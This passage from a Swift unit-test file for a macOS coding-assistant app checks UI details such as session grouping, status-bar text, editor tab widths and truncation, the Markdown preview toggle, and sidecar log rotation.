        runner.expect(PlanBrowse.startsExpanded(plan("a", "A", done: 2, of: 2), isActive: true) == false, "finished is folded even when active")
        runner.expect(PlanBrowse.startsExpanded(plan("a", "A", done: 1, of: 2), isActive: true), "active and unfinished: open")
        runner.expect(PlanBrowse.startsExpanded(plan("a", "A", done: 1, of: 2), isActive: false) == false, "unfinished but not active: folded")
    }

    runner.test("sub-steps of a finished step fold away; those of a step still in play stay open") {
        let sub = [TodoItem(content: "a", status: "completed", activeForm: nil)]
        runner.expect(PlanBrowse.subStepsStartOpen(PlanStep(content: "x", status: "in_progress", subtasks: sub)), "in progress: open")
        runner.expect(PlanBrowse.subStepsStartOpen(PlanStep(content: "x", status: "pending", subtasks: sub)), "pending: open")
        runner.expect(!PlanBrowse.subStepsStartOpen(PlanStep(content: "x", status: "completed", subtasks: sub)), "done: folded")
    }
}

runner.suite("status-bar-text-r2-14") {
    runner.test("the context figure states its limit") {
        runner.expect(StatusBarText.windowLabel(1_000_000), equals: "1M", "a million")
        runner.expect(StatusBarText.windowLabel(200_000), equals: "200K", "two hundred thousand")
        runner.expect(StatusBarText.windowLabel(1_500_000), equals: "1.5M", "a fraction of a million")
        runner.expect(StatusBarText.windowLabel(1_048_576), equals: "1M", "binary million reads as a million")
        runner.expect(StatusBarText.context(residentTokens: 196_400, window: 1_000_000, full: true), equals: "ctx 196K / 1M", "full")
        runner.expect(StatusBarText.context(residentTokens: 196_400, window: 1_000_000, full: false), equals: "196K/1M", "compact")
        runner.expect(StatusBarText.context(residentTokens: 4_000, window: 0, full: true), equals: "ctx 4K", "no known window, no invented limit")
    }
    runner.test("the cost figure says what period it is") {
        runner.expect(StatusBarText.costChip("\u{2248}$431.27", full: true), equals: "today \u{2248}$431.27", "full")
        runner.expect(StatusBarText.costChip("\u{2248}$431.27", full: false), equals: "\u{2248}$431.27", "compact keeps the figure alone")
    }
    runner.test("the sync figure says what it counts, in plain numbers") {
        let help = StatusBarText.syncHelp(ahead: 2171, behind: 0, upstream: "origin/feature/x")
        runner.expect(help.contains("2171 commits not pushed"), "ahead, without a thousands separator that reads as a decimal")
        runner.expect(help.contains("origin/feature/x"), "names the upstream")
        runner.expect(help.contains("Click to pull, then push"), "and what a click does")
        runner.expect(StatusBarText.syncHelp(ahead: 1, behind: 3, upstream: "origin/main").contains("1 commit not pushed"), "singular")
        runner.expect(StatusBarText.syncHelp(ahead: 1, behind: 3, upstream: "origin/main").contains("3 commits to pull"), "behind")
        runner.expect(StatusBarText.syncHelp(ahead: 0, behind: 0, upstream: "origin/main").contains("Up to date"), "nothing to move")
    }
    runner.test("the graph and reads counter is explained as how MARVIN worked, not as an error") {
        let text = StatusBarText.graphReadsHelp(graph: 164, reads: 273, hint: "Reads outpace graph lookups")
        runner.expect(text.contains("164 graph lookups") && text.contains("273 file reads"), "both numbers in words")
        runner.expect(text.contains("not an error"), "and the word that stops it reading as one")
        runner.expect(text.contains("Reads outpace graph lookups"), "the existing hint stays")
    }
}

// ─── Sessions pane, round 3 (25.11.2026): every group collapses, Finished is quiet, the badge counts what needs a person ───

runner.suite("sessions-groups-r3") {
    let now = Date(timeIntervalSince1970: 3_000_000)
    func ago(_ minutes: Double) -> Date { now.addingTimeInterval(-minutes * 60) }

    runner.test("groups appear in the order attention asks for them") {
        runner.expect(SessionGroupId.displayOrder.map(\.rawValue),
                      equals: ["needsYou", "working", "waiting", "finished", "integrate", "idle", "history"],
                      "Needs you, Working, Waiting, Finished, then the quiet ones")
    }
    runner.test("collapse state toggles, and survives a round trip through storage, per project") {
        var c = SessionGroupCollapse()
        runner.expect(!c.isCollapsed(.finished), "everything starts open")
        c.toggle(.finished)
        runner.expect(c.isCollapsed(.finished), "toggled shut")
        runner.expect(!c.isCollapsed(.idle), "only that group")
        let back = SessionGroupCollapse(stored: c.stored)
        runner.expect(back, equals: c, "restored from what was stored")
        runner.expect(SessionGroupCollapse(stored: ["finished", "nonsense"]).isCollapsed(.finished), "an unknown name is ignored, the known one kept")
        runner.expect(SessionGroupCollapse(stored: nil), equals: SessionGroupCollapse(), "nothing stored, nothing collapsed")
        c.toggle(.finished)
        runner.expect(!c.isCollapsed(.finished), "toggled open again")
        runner.expect(SessionGroupCollapse.storageKey(projectId: "p1") != SessionGroupCollapse.storageKey(projectId: "p2"), "one key per project")
    }
    runner.test("a finished session nobody can select leaves after an hour, and a merged one after minutes") {
        runner.expect(!FinishedPolicy.isSettled(hasTab: false, merged: false, endedAt: ago(59), now: now), "59 minutes: still worth a glance")
        runner.expect(FinishedPolicy.isSettled(hasTab: false, merged: false, endedAt: ago(61), now: now), "an hour: nobody is going to look")
        runner.expect(!FinishedPolicy.isSettled(hasTab: false, merged: true, endedAt: ago(2), now: now), "merged two minutes ago: the person may still want to see it land")
        runner.expect(FinishedPolicy.isSettled(hasTab: false, merged: true, endedAt: ago(6), now: now), "merged and six minutes old: gone")
        runner.expect(!FinishedPolicy.isSettled(hasTab: true, merged: true, endedAt: ago(5_000), now: now), "a tab is still a reminder, however old and however merged")
        runner.expect(!FinishedPolicy.isSettled(hasTab: false, merged: false, endedAt: nil, now: now), "no end time makes no claim")
    }
    runner.test("Finished shows the five most recent, merged ones last, and says how many it holds back") {
        var rows: [FinishedPolicy.Row] = (0..<8).map { FinishedPolicy.Row(id: "r\($0)", endedAt: ago(Double($0) + 1), hasTab: true, merged: false) }
        rows.append(.init(id: "merged-new", endedAt: ago(0.5), hasTab: true, merged: true))
        let quiet = FinishedPolicy.plan(rows, showAll: false)
        runner.expect(quiet.shown, equals: ["r0", "r1", "r2", "r3", "r4"], "newest first, the merged one does not take a place")
        runner.expect(quiet.hiddenCount, equals: 4, "three more plus the merged one")
        runner.expect(FinishedPolicy.plan(rows, showAll: true).shown.count, equals: 9, "Show all shows all")
        runner.expect(FinishedPolicy.plan(rows, showAll: true).shown.last, equals: "merged-new", "the merged one is still last")
        runner.expect(FinishedPolicy.plan(Array(rows.prefix(5)), showAll: false).hiddenCount, equals: 0, "five or fewer: nothing to reveal")
        runner.expect(FinishedPolicy.plan([], showAll: false).shown, equals: [], "empty")
    }
    runner.test("marking everything reviewed writes marks only, and Undo puts back exactly what was there") {
        let reviewed: [String: Date] = ["b": ago(500)]
        let ended: [String: Date] = ["a": ago(30), "b": ago(20), "c": ago(10)]
        let out = ReviewMarks.markAll(ids: ["a", "b", "c"], reviewed: reviewed, lastTurnAt: { ended[$0] }, now: now)
        runner.expect(out.reviewed["a"], equals: now, "a is marked at now")
        runner.expect(out.reviewed["b"], equals: now, "b's older mark moves forward")
        runner.expect(out.reviewed.count, equals: 3, "nothing else gained a mark")
        let undone = ReviewMarks.undo(out.undo, reviewed: out.reviewed)
        runner.expect(undone, equals: reviewed, "back to one old mark, the other two have none again")
        var touched = out.reviewed
        touched["a"] = now.addingTimeInterval(60)
        runner.expect(ReviewMarks.undo(out.undo, reviewed: touched)["a"], equals: now.addingTimeInterval(60), "a mark made since is not taken back")
        let again = ReviewMarks.markAll(ids: ["a"], reviewed: out.reviewed, lastTurnAt: { ended[$0] }, now: now)
        runner.expect(again.undo.isEmpty, "nothing changed, nothing to undo")
    }
    runner.test("merged and removed worktrees say so, in a word, on the row") {
        func entry(_ mutate: (inout SessionEntry) -> Void) -> SessionEntry {
            var e = SessionEntry(id: "x"); e.lastTurnAt = ago(30); e.diff = SessionDiffSummary(added: 3, removed: 1, files: 2); mutate(&e); return e
        }
        let merged = entry { $0.worktree = .init(slug: "s", branch: "marvin/tab/x", state: "merged", commits: 2, dirty: false, mergedInto: "main") }
        runner.expect(merged.isMergedOrGone, "merged")
        runner.expect(SessionRowText.keyFact(.finished, merged, now: now), equals: "merged", "named on line 2")
        let gone = entry { $0.tree = SessionTreeWire(mode: .worktree, slug: "s", branch: "marvin/tab/x", present: false) }
        runner.expect(gone.isMergedOrGone, "the checkout is gone")
        runner.expect(SessionRowText.keyFact(.finished, gone, now: now), equals: "worktree gone", "named on line 2")
        let live = entry { $0.tree = SessionTreeWire(mode: .worktree, slug: "s", branch: "marvin/tab/x", present: true) }
        runner.expect(!live.isMergedOrGone, "a present checkout is not gone")
        runner.expect(!entry { _ in }.isMergedOrGone, "a shared checkout has nothing to lose")
        runner.expect(SessionRowText.keyFact(.finished, live, now: now), equals: "2 files \u{B7} +3 \u{2212}1", "an ordinary finished row keeps its changes line")
    }
    runner.test("a narrow Finished row drops the word its group header already says") {
        var e = SessionEntry(id: "x"); e.lastTurnAt = ago(14 * 60)
        runner.expect(SessionRowText.narrowSentence(.finished, e, now: now), equals: "14h ago", "just the age")
        runner.expect(SessionRowText.stateSentence(.finished, e, now: now), equals: "Finished 14h ago", "the full sentence is unchanged")
        runner.expect(SessionRowText.narrowSentence(.waiting, e, now: now), equals: SessionRowText.stateSentence(.waiting, e, now: now), "other states keep theirs")
        runner.expect(SessionRowText.narrowSentence(.finished, SessionEntry(id: "y"), now: now), equals: "Finished", "no end time, no invented age")
    }
    runner.test("the rail badge counts what needs a person, not history") {
        let items: [FleetItem] =
            [FleetItem(state: .needsYou(1))]
            + [FleetItem(state: .failed, hasTab: true, endedAt: ago(600))]
            + [FleetItem(state: .interrupted, hasTab: false, endedAt: ago(10))]
            + [FleetItem(state: .failed, hasTab: false, endedAt: ago(600))]
            + (0..<3).map { _ in FleetItem(state: .finished, hasTab: true) }
            + (0..<45).map { _ in FleetItem(state: .finished, hasTab: false) }
            + [FleetItem(state: .waiting, waitingSince: ago(20))]
        let c = SessionFleet.counts(items, now: now)
        runner.expect(c.finished, equals: 3, "finished counts the ones with a tab; the 45 without are history")
        runner.expect(c.attention, equals: 2, "a failure with a tab, and a fresh cut-off without one; a stale tabless failure is history")
        let badge = SessionFleet.badge(c)
        runner.expect(badge?.count, equals: 1 + 2 + 3 + 1, "needs you, failed/cut off, finished with a tab, long wait")
        runner.expect(badge?.tone, equals: .urgent, "a person is wanted")
        runner.expect(badge?.help.contains("2 failed or cut off") == true, "and the tooltip says what the number is")
        runner.expect(SessionFleet.summary(c, detail: .full).contains("3 finished"), "the status bar reads the same finished count as the badge")
        runner.expect(SessionFleet.summary(c, detail: .full).contains("2 failed"), "and the failures, which the badge also counts")
        runner.expect(SessionFleet.badge(SessionFleet.counts([FleetItem(state: .finished, hasTab: false)], now: now)) == nil, "a tabless finished session alone lights nothing")
    }
}

// MARK: - editor area regressions (owner, 25.11.2026: tab bar, Markdown preview toggle, header gone)
//
// The W-11 work-area change put `.clipped()` on the editor column. Clipping an
// AppKit-backed view (the `VSplitView` inside it) drops the safe area SwiftUI hands
// its content, so the tab bar and the file header - 61 pt of chrome - were laid
// out UNDER the 52 pt title bar and the editor looked chromeless. Nothing in the
// code had been deleted, which is why a read of the source found nothing. These
// tests pin the decisions as values and the source shape that lost them.

private let editorMacosDir = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().path

runner.suite("editor area: Markdown preview toggle") {
    runner.test("only Markdown files have a preview") {
        runner.expect(MarkdownPreviewToggle.isPreviewable("/p/docs/0616-adr.md"), ".md")
        runner.expect(MarkdownPreviewToggle.isPreviewable("/p/README.MARKDOWN"), "case does not matter")
        runner.expect(MarkdownPreviewToggle.isPreviewable("/p/page.mdx"), ".mdx")
        runner.expect(!MarkdownPreviewToggle.isPreviewable("/p/Sources/App.swift"), "source has none")
        runner.expect(!MarkdownPreviewToggle.isPreviewable("/p/notes"), "no extension")
    }
    runner.test("a Markdown file opens as source, and a toggle flips only that file") {
        var previewing: Set<String> = []
        runner.expect(MarkdownPreviewToggle.mode(for: "/p/a.md", previewing: previewing), equals: .source, "the default is the source")
        MarkdownPreviewToggle.toggle("/p/a.md", in: &previewing)
        runner.expect(MarkdownPreviewToggle.mode(for: "/p/a.md", previewing: previewing), equals: .preview, "after one toggle")
        runner.expect(MarkdownPreviewToggle.mode(for: "/p/b.md", previewing: previewing), equals: .source, "another file is untouched")
        MarkdownPreviewToggle.toggle("/p/a.md", in: &previewing)
        runner.expect(MarkdownPreviewToggle.mode(for: "/p/a.md", previewing: previewing), equals: .source, "and back")
    }
    runner.test("a file with no preview is never previewed, whatever the set holds") {
        runner.expect(MarkdownPreviewToggle.mode(for: "/p/a.swift", previewing: ["/p/a.swift"]), equals: .source, "no preview for source")
        var previewing: Set<String> = []
        MarkdownPreviewToggle.toggle("/p/a.swift", in: &previewing)
        runner.expect(previewing.isEmpty, "toggling a non-Markdown file changes nothing")
    }
    runner.test("the control names the action it will perform, not the state it is in") {
        let toSource = MarkdownPreviewToggle.control(for: .preview)
        runner.expect(toSource.title, equals: "Show Source", "showing the preview, the button goes to the source")
        runner.expect(toSource.accessibilityLabel, equals: "Show Markdown source", "spoken the same way")
        runner.expect(toSource.help.contains("⇧⌘V"), "and the key is in the tooltip")
        let toPreview = MarkdownPreviewToggle.control(for: .source)
        runner.expect(toPreview.title, equals: "Preview", "showing the source, the button goes to the preview")
        runner.expect(toPreview.accessibilityLabel, equals: "Preview rendered Markdown", "spoken the same way")
        runner.expect(toPreview.systemImage != toSource.systemImage, "the icon changes with the action")
    }
}

runner.suite("editor area: tabs") {
    let tabs = ["/p/a.swift", "/p/b.md", "/p/c.go"]
    runner.test("closing the selected tab selects the one that took its place, else the one before") {
        runner.expect(EditorTabs.selectionAfterClosing("/p/b.md", in: tabs, selected: "/p/b.md"), equals: "/p/c.go", "the next tab")
        runner.expect(EditorTabs.selectionAfterClosing("/p/c.go", in: tabs, selected: "/p/c.go"), equals: "/p/b.md", "the last one falls back to the previous")
        runner.expect(EditorTabs.selectionAfterClosing("/p/a.swift", in: ["/p/a.swift"], selected: "/p/a.swift"), equals: nil, "the only tab leaves none")
    }
    runner.test("closing a tab that is not selected keeps the selection") {
        runner.expect(EditorTabs.selectionAfterClosing("/p/a.swift", in: tabs, selected: "/p/c.go"), equals: "/p/c.go", "selection stays")
        runner.expect(EditorTabs.selectionAfterClosing("/p/zzz", in: tabs, selected: "/p/c.go"), equals: "/p/c.go", "an unknown path changes nothing")
    }
}

runner.suite("editor area: tab width, truncation and equal names") {
    let slug = "0659-a-delegated-worker-writes-the-team-cache-entries-through-a-narrow-interface-that-applies-the-same-eviction-rules-as-the-main-process-and-keeps-its-hit-counters-private-to-the-operator-always-x87.md"
    let root = "/w/proj"
    let long = "\(root)/docs/adr/\(slug)"
    let short = "\(root)/docs/adr/14ebe4.md"
    let ellipsis = "\u{2026}"

    runner.test("a name that fits is left alone") {
        runner.expect(EditorTabTitle.shorten("main.swift", maxChars: 12), equals: "main.swift", "fits")
        runner.expect(EditorTabTitle.shorten("main.swift", maxChars: 10), equals: "main.swift", "fits exactly")
    }
    runner.test("a long name is cut in the middle: the start and the extension survive") {
        let s = EditorTabTitle.shorten(slug, maxChars: 19)
        runner.expect(s.count, equals: 19, "exactly the budget")
        runner.expect(s.hasPrefix("0659-a-deleg"), "the distinguishing start is kept: \(s)")
        runner.expect(s.hasSuffix("87.md"), "the extension and the last two characters are kept: \(s)")
        runner.expect(s.filter { String($0) == ellipsis }.count, equals: 1, "one ellipsis")
        runner.expect(!s.hasPrefix(ellipsis), "never cut from the front")
    }
    runner.test("a name without an extension and a hidden file are cut the same way") {
        let a = EditorTabTitle.shorten("Dockerfile.production-build-image", maxChars: 14)
        runner.expect(a.count, equals: 14, "budget kept: \(a)")
        runner.expect(a.hasPrefix("Dockerf") || a.hasPrefix("Dockerfi"), "start kept: \(a)")
        runner.expect(a.hasSuffix("image"), "an extension-less name keeps its last characters: \(a)")
        let b = EditorTabTitle.shorten(".gitignore-template-extra", maxChars: 12)
        runner.expect(b.count, equals: 12, "a dotfile keeps the budget: \(b)")
        runner.expect(b.hasPrefix(".gitig"), "and its start: \(b)")
        let c = EditorTabTitle.shorten("foo.test.integration.ts", maxChars: 14)
        runner.expect(c.hasSuffix(".ts"), "the last extension is kept: \(c)")
    }
    runner.test("a very small budget still shows the start and says it was cut") {
        let s = EditorTabTitle.shorten(slug, maxChars: 5)
        runner.expect(s.count, equals: 5, "budget kept")
        runner.expect(s.contains(ellipsis), "marked as cut: \(s)")
        runner.expect(s.hasPrefix("0659"), "start kept: \(s)")
        runner.expect(EditorTabTitle.shorten(slug, maxChars: 0), equals: ellipsis, "nothing to spend")
    }
    runner.test("a name is never longer than its budget, whatever the budget") {
        for n in 1...60 {
            let s = EditorTabTitle.shorten(slug, maxChars: n)
            runner.expect(s.count <= n, "budget \(n) got \(s.count)")
        }
    }

    runner.test("equal base names are told apart by their nearest folder, deeper only when needed") {
        let q = EditorTabQualifiers.qualifiers(for: ["/w/proj/a/index.ts", "/w/proj/b/index.ts", "/w/proj/c/other.ts"], root: root)
        runner.expect(q["/w/proj/a/index.ts"], equals: "a", "parent folder")
        runner.expect(q["/w/proj/b/index.ts"], equals: "b", "parent folder")
        runner.expect(q["/w/proj/c/other.ts"] == nil, "a unique name needs no qualifier")
        let deep = EditorTabQualifiers.qualifiers(for: ["/w/proj/x/api/index.ts", "/w/proj/y/api/index.ts"], root: root)
        runner.expect(deep["/w/proj/x/api/index.ts"], equals: "x/api", "the same parent name goes one level up")
        runner.expect(deep["/w/proj/y/api/index.ts"], equals: "y/api", "both sides")
        let top = EditorTabQualifiers.qualifiers(for: ["/w/proj/index.ts", "/w/proj/src/index.ts"], root: root)
        runner.expect(top["/w/proj/index.ts"], equals: "/", "a file at the project root says so")
        runner.expect(top["/w/proj/src/index.ts"], equals: "src", "the other by its folder")
        let outside = EditorTabQualifiers.qualifiers(for: ["/etc/hosts", "/w/proj/hosts"], root: root)
        runner.expect(outside["/etc/hosts"], equals: "etc", "outside the project, the folder it is in")
    }

    runner.test("the label keeps the name and spends what is left on the folder, or shows it short") {
        let roomy = EditorTabTitle.fit(name: "index.ts", qualifier: "api", budget: 19)
        runner.expect(roomy, equals: EditorTabTitle.Fit(name: "index.ts", qualifier: "api"), "room for both")
        let tight = EditorTabTitle.fit(name: "index.ts", qualifier: "api/v2/handlers", budget: 16)
        runner.expect(tight.name, equals: "index.ts", "the name is whole")
        runner.expect((tight.qualifier ?? "").count <= 7, "the folder takes what is left: \(tight.qualifier ?? "nil")")
        let none = EditorTabTitle.fit(name: "a-longer-file-name.ts", qualifier: "api", budget: 11)
        runner.expect(none.qualifier != nil && (none.name.count + 1 + (none.qualifier ?? "").count) <= 11, "both fit the budget: \(none)")
        let noQ = EditorTabTitle.fit(name: slug, qualifier: nil, budget: 19)
        runner.expect(noQ.name.count, equals: 19, "no folder: the name gets everything")
        runner.expect(noQ.qualifier == nil, "and no folder is invented")
    }

    runner.test("one long name never takes the bar: its tab stops at the maximum") {
        let plan = EditorTabPlan.make(paths: [long, short], root: root, dirty: [], available: 1250)
        runner.expect(plan.tabs.count, equals: 2, "two tabs")
        runner.expect(plan.tabs[0].width <= EditorTabWidths.maxWidth, "the long tab is at most the maximum: \(plan.tabs[0].width)")
        runner.expect(plan.tabs[0].width, equals: EditorTabWidths.maxWidth, "and uses all of it")
        runner.expect(plan.tabs[1].width >= EditorTabWidths.minWidth, "the short tab is not squeezed below the minimum")
        runner.expect(plan.tabs[1].shownName, equals: "14ebe4.md", "its name is whole, not cut from the front")
        runner.expect(plan.tabs[0].shownName.hasPrefix("0659-a-deleg") && plan.tabs[0].shownName.hasSuffix(".md"), "the long name keeps start and extension")
        runner.expect(!plan.overflows, "two tabs fit in 1250")
    }
    runner.test("the tooltip and the spoken label carry the whole name and the project path") {
        let plan = EditorTabPlan.make(paths: [long], root: root, dirty: [], available: 900)
        runner.expect(plan.tabs[0].help, equals: "docs/adr/\(slug)", "tooltip: the path from the project root")
        runner.expect(plan.tabs[0].accessibilityLabel.contains(slug), "spoken: the whole name")
        runner.expect(plan.tabs[0].accessibilityLabel.contains("docs/adr"), "and where it is")
        runner.expect(plan.tabs[0].fileName, equals: slug, "the file name stays whole in the plan")
    }

    runner.test("tabs that fit keep their natural width; short names are not stretched to the maximum") {
        let w = EditorTabWidths.distribute(ideals: [150, 160, 170], available: 1000)
        runner.expect(w.widths, equals: [150, 160, 170], "unchanged")
        runner.expect(!w.overflows, "fits")
        let tiny = EditorTabWidths.distribute(ideals: [10, 400], available: 1000)
        runner.expect(tiny.widths, equals: [EditorTabWidths.minWidth, EditorTabWidths.maxWidth], "clamped to the minimum and the maximum")
    }
    runner.test("when they do not fit, the widest give way first and the short ones keep what they have") {
        let lo = EditorTabWidths.minWidth, hi = EditorTabWidths.maxWidth, gap = EditorTabWidths.spacing
        let avail = 2 * hi + lo + 2 * gap - 40
        let w = EditorTabWidths.distribute(ideals: [hi, hi, lo], available: avail)
        runner.expect(w.widths[2], equals: lo, "the short one is untouched")
        runner.expect(w.widths[0], equals: w.widths[1], "the two long ones share the loss evenly")
        runner.expect(w.widths[0] < hi && w.widths[0] >= lo, "and both shrank: \(w.widths[0])")
        let used = w.widths.reduce(0, +) + 2 * gap
        runner.expect(used <= avail && used > avail - 3, "the bar is filled, not under-used: \(used) of \(avail)")
        runner.expect(!w.overflows, "no scrolling yet")
    }
    runner.test("only below the minimum does the bar overflow") {
        let lo = EditorTabWidths.minWidth, gap = EditorTabWidths.spacing
        let ideals = [CGFloat](repeating: EditorTabWidths.maxWidth, count: 8)
        let exact = EditorTabWidths.distribute(ideals: ideals, available: 8 * lo + 7 * gap)
        runner.expect(!exact.overflows, "eight tabs at exactly the minimum fit")
        runner.expect(exact.widths.allSatisfy { $0 == lo }, "all at the minimum")
        let over = EditorTabWidths.distribute(ideals: ideals, available: 8 * lo + 7 * gap - 1)
        runner.expect(over.overflows, "one point short: scroll")
        runner.expect(over.widths.allSatisfy { $0 == lo }, "never below the minimum")
        runner.expect(EditorTabWidths.distribute(ideals: [], available: 500).widths.isEmpty, "no tabs, no widths")
        runner.expect(!EditorTabWidths.distribute(ideals: [], available: 500).overflows, "and nothing overflows")
    }
    runner.test("widths always honour the bounds, the total and the order (400 random bars)") {
        var seed: UInt64 = 0x9E3779B97F4A7C15
        func next() -> Double {
            seed = seed &* 6364136223846793005 &+ 1442695040888963407
            return Double(seed >> 33) / Double(1 << 31)
        }
        var bad = 0
        for _ in 0..<400 {
            let n = 1 + Int(next() * 12)
            let ideals = (0..<n).map { _ in CGFloat(40 + next() * 400) }
            let avail = CGFloat(200 + next() * 1400)
            let r = EditorTabWidths.distribute(ideals: ideals, available: avail)
            let total = r.widths.reduce(0, +) + CGFloat(n - 1) * EditorTabWidths.spacing
            let bounded = r.widths.allSatisfy { $0 >= EditorTabWidths.minWidth && $0 <= EditorTabWidths.maxWidth }
            let fitsOrOverflows = r.overflows ? total > avail : total <= avail + 0.001
            var ordered = true
            for i in 0..<n { for j in 0..<n where ideals[i] > ideals[j] && r.widths[i] + 0.001 < r.widths[j] { ordered = false } }
            if !(bounded && fitsOrOverflows && ordered && r.widths.count == n) { bad += 1 }
        }
        runner.expect(bad, equals: 0, "every random bar obeyed the rules")
    }

    runner.test("six tabs of mixed length in a narrow bar all stay readable; a dirty tab keeps room for its dot") {
        let paths = ["\(root)/a.go", "\(root)/docs/adr/\(slug)", "\(root)/src/Main.swift", "\(root)/README.md",
                     "\(root)/internal/service/handler_test.go", "\(root)/docs/0616-ledger-retention.md"]
        let narrow = EditorTabPlan.make(paths: paths, root: root, dirty: [paths[2]], available: 980 - 330)
        runner.expect(narrow.tabs.count, equals: 6, "six tabs")
        runner.expect(narrow.tabs.allSatisfy { $0.width >= EditorTabWidths.minWidth && $0.width <= EditorTabWidths.maxWidth }, "all within the bounds")
        runner.expect(narrow.tabs[0].shownName, equals: "a.go", "the short name is whole")
        runner.expect(narrow.tabs[3].shownName, equals: "README.md", "so is README.md")
        let wide = EditorTabPlan.make(paths: paths, root: root, dirty: [], available: 1500 - 330)
        runner.expect(wide.tabs.map { $0.width }.reduce(0, +) <= 1500 - 330, "never wider than the bar")
        let dirty = EditorTabPlan.make(paths: [paths[4]], root: root, dirty: [paths[4]], available: 600)
        let clean = EditorTabPlan.make(paths: [paths[4]], root: root, dirty: [], available: 600)
        runner.expect(dirty.tabs[0].width >= clean.tabs[0].width, "a dirty tab asks for at least the width of a clean one (the dot has its own room)")
    }
    runner.test("two files with one base name are told apart in the tab") {
        let plan = EditorTabPlan.make(paths: ["\(root)/web/index.ts", "\(root)/api/index.ts", "\(root)/README.md"], root: root, dirty: [], available: 1000)
        runner.expect(plan.tabs[0].shownQualifier, equals: "web", "folder on the first")
        runner.expect(plan.tabs[1].shownQualifier, equals: "api", "folder on the second")
        runner.expect(plan.tabs[2].shownQualifier == nil, "none on the unique one")
        runner.expect(plan.tabs[0].help, equals: "web/index.ts", "and the tooltip says where")
    }

    runner.test("the header path: the folder is shortened from the front, the file name keeps its start and extension") {
        let fits = EditorHeaderPath.fit(relativePath: "docs/adr/0001-x.md", budget: 80)
        runner.expect(fits, equals: EditorHeaderPath.Fit(folder: "docs/adr/", name: "0001-x.md"), "whole, split at the last slash")
        let narrow = EditorHeaderPath.fit(relativePath: "docs/adr/\(slug)", budget: 60)
        runner.expect(narrow.folder.count + narrow.name.count <= 60, "within the budget: \(narrow)")
        runner.expect(narrow.name.hasPrefix("0659-a-delegated"), "the name keeps its start: \(narrow.name)")
        runner.expect(narrow.name.hasSuffix(".md"), "and its extension: \(narrow.name)")
        runner.expect(narrow.folder.hasSuffix("adr/"), "the folder keeps the part nearest the file: \(narrow.folder)")
        let deep = EditorHeaderPath.fit(relativePath: "a/very/deep/tree/of/folders/inside/main.swift", budget: 30)
        runner.expect(deep.folder.hasPrefix("\(ellipsis)/"), "dropped leading folders are marked: \(deep.folder)")
        runner.expect(deep.folder.hasSuffix("inside/") && deep.name == "main.swift", "nearest folder and whole name: \(deep)")
        runner.expect(deep.folder.count + deep.name.count <= 30, "within the budget")
        let bare = EditorHeaderPath.fit(relativePath: "Makefile", budget: 30)
        runner.expect(bare, equals: EditorHeaderPath.Fit(folder: "", name: "Makefile"), "a file at the root has no folder")
    }
}

// MARK: - sidecar launch: heap ceiling and a log that survives a restart (2026-12-03 OOM)
runner.suite("sidecar launch") {
    runner.test("node gets the 8 GB old-space ceiling before server.js") {
        let args = SidecarLaunch.nodeArguments(serverPath: "/x/server.js")
        runner.expect(args, equals: ["--max-old-space-size=8192", "/x/server.js"], "argv")
    }
    let dir = FileManager.default.temporaryDirectory.appendingPathComponent("marvin-sidecar-log-\(UUID().uuidString)")
    let log = dir.appendingPathComponent("sidecar.log")
    runner.test("a restart keeps the previous process's log (no truncation)") {
        SidecarLaunch.prepareLog(at: log)
        runner.expect(FileManager.default.fileExists(atPath: log.path), "created when missing")
        try? "FATAL ERROR: Reached heap limit\n".write(to: log, atomically: true, encoding: .utf8)
        SidecarLaunch.prepareLog(at: log)
        let kept = (try? String(contentsOf: log, encoding: .utf8)) ?? ""
        runner.expect(kept.contains("Reached heap limit"), "crash record survives the next start")
    }
    runner.test("past the size limit it rotates to .1 and starts a fresh file") {
        SidecarLaunch.prepareLog(at: log, rotateAtBytes: 8)
        let rotated = (try? String(contentsOf: log.appendingPathExtension("1"), encoding: .utf8)) ?? ""
        runner.expect(rotated.contains("Reached heap limit"), "old content moved to sidecar.log.1")
        let size = ((try? FileManager.default.attributesOfItem(atPath: log.path))?[.size] as? NSNumber)?.intValue ?? -1
        runner.expect(size, equals: 0, "fresh log is empty")
    }
    try? FileManager.default.removeItem(at: dir)
}

runner.suite("editor area: the chrome must not be laid out under the title bar") {
    // The two files, as they ship.
    let fileViewer = (try? String(contentsOfFile: editorMacosDir + "/MARVIN/FileViewerView.swift", encoding: .utf8)) ?? ""
    let contentView = (try? String(contentsOfFile: editorMacosDir + "/MARVIN/ContentView.swift", encoding: .utf8)) ?? ""

    runner.test("the shipped editor builds the tab bar, the header, the Markdown preview and the toggle") {
        runner.expect(!fileViewer.isEmpty && !contentView.isEmpty, "both files were read")
        let hits = EditorSourceGuard.violations(fileViewer: fileViewer, contentView: contentView)
        runner.expect(hits.isEmpty, "the editor lost: \(hits.joined(separator: "; "))")
    }

    runner.test("the guard fails on each shape that lost the editor chrome") {
        let fv = EditorGuardFixtures.fileViewer
        let cv = EditorGuardFixtures.contentView
        func dropLines(_ text: String, containing needle: String) -> String {
            text.components(separatedBy: "\n").filter { !$0.contains(needle) }.joined(separator: "\n")
        }
        func swapped(_ text: String) -> String {
            text.components(separatedBy: "\n").map { line -> String in
                let t = line.trimmingCharacters(in: .whitespaces)
                if t == "tabBar" { return line.replacingOccurrences(of: "tabBar", with: "header") }
                if t == "header" { return line.replacingOccurrences(of: "header", with: "tabBar") }
                return line
            }.joined(separator: "\n")
        }
        let ok = EditorSourceGuard.violations(fileViewer: fv, contentView: cv)
        runner.expect(ok.isEmpty, "the fixtures are a passing editor: \(ok)")

        let noTabBar = fv.components(separatedBy: "\n").filter { $0.trimmingCharacters(in: .whitespaces) != "tabBar" }.joined(separator: "\n")
        runner.expect(noTabBar != fv && !EditorSourceGuard.violations(fileViewer: noTabBar, contentView: cv).isEmpty,
                      "a body without the tab bar")
        let noPreview = fv.replacingOccurrences(of: "MarkdownFilePreview(", with: "Text(")
        runner.expect(!EditorSourceGuard.violations(fileViewer: noPreview, contentView: cv).isEmpty,
                      "a content branch without the Markdown preview")
        let noToggle = fv.replacingOccurrences(of: "MarkdownPreviewToggle.control(", with: "other(")
        runner.expect(!EditorSourceGuard.violations(fileViewer: noToggle, contentView: cv).isEmpty,
                      "a header whose toggle is not built from the rule")
        let wrongOrder = swapped(fv)
        runner.expect(wrongOrder != fv && !EditorSourceGuard.violations(fileViewer: wrongOrder, contentView: cv).isEmpty,
                      "the header above the tab bar")
        let bareClip = cv.replacingOccurrences(of: ".opacity(fills ? 0 : 1)", with: ".clipped()")
        runner.expect(bareClip != cv && !EditorSourceGuard.violations(fileViewer: fv, contentView: bareClip).isEmpty,
                      "the W-11 shape: a clip on the editor column")
